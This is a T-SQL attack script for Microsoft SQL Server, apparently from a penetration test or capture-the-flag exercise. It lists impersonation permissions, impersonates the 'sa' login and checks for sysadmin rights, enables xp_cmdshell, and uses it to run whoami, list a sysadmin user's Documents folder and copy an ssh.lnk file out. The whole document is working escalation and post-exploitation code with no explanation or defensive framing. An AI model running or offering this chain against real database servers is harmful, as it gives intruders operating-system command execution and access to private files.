SET NOCOUNT ON;
PRINT '=== impersonation perms ===';
SELECT pr.name AS grantee, p.permission_name, p.state_desc, e.name AS target
FROM sys.server_permissions p
JOIN sys.server_principals pr ON p.grantee_principal_id = pr.principal_id
LEFT JOIN sys.server_principals e ON p.major_id = e.principal_id
WHERE p.permission_name = 'IMPERSONATE';
PRINT '=== try impersonate sa ===';
EXECUTE AS LOGIN = 'sa';
SELECT SUSER_SNAME() AS now_user, IS_SRVROLEMEMBER('sysadmin') AS is_sa;
PRINT '=== enable xp_cmdshell ===';
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
PRINT '=== whoami ===';
EXEC xp_cmdshell 'whoami';
PRINT '=== list docs ===';
EXEC xp_cmdshell 'cmd /c dir "C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents" /a';
PRINT '=== copy lnk ===';
EXEC xp_cmdshell 'cmd /c copy "C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk" C:\IT\ssh.lnk';
REVERT;
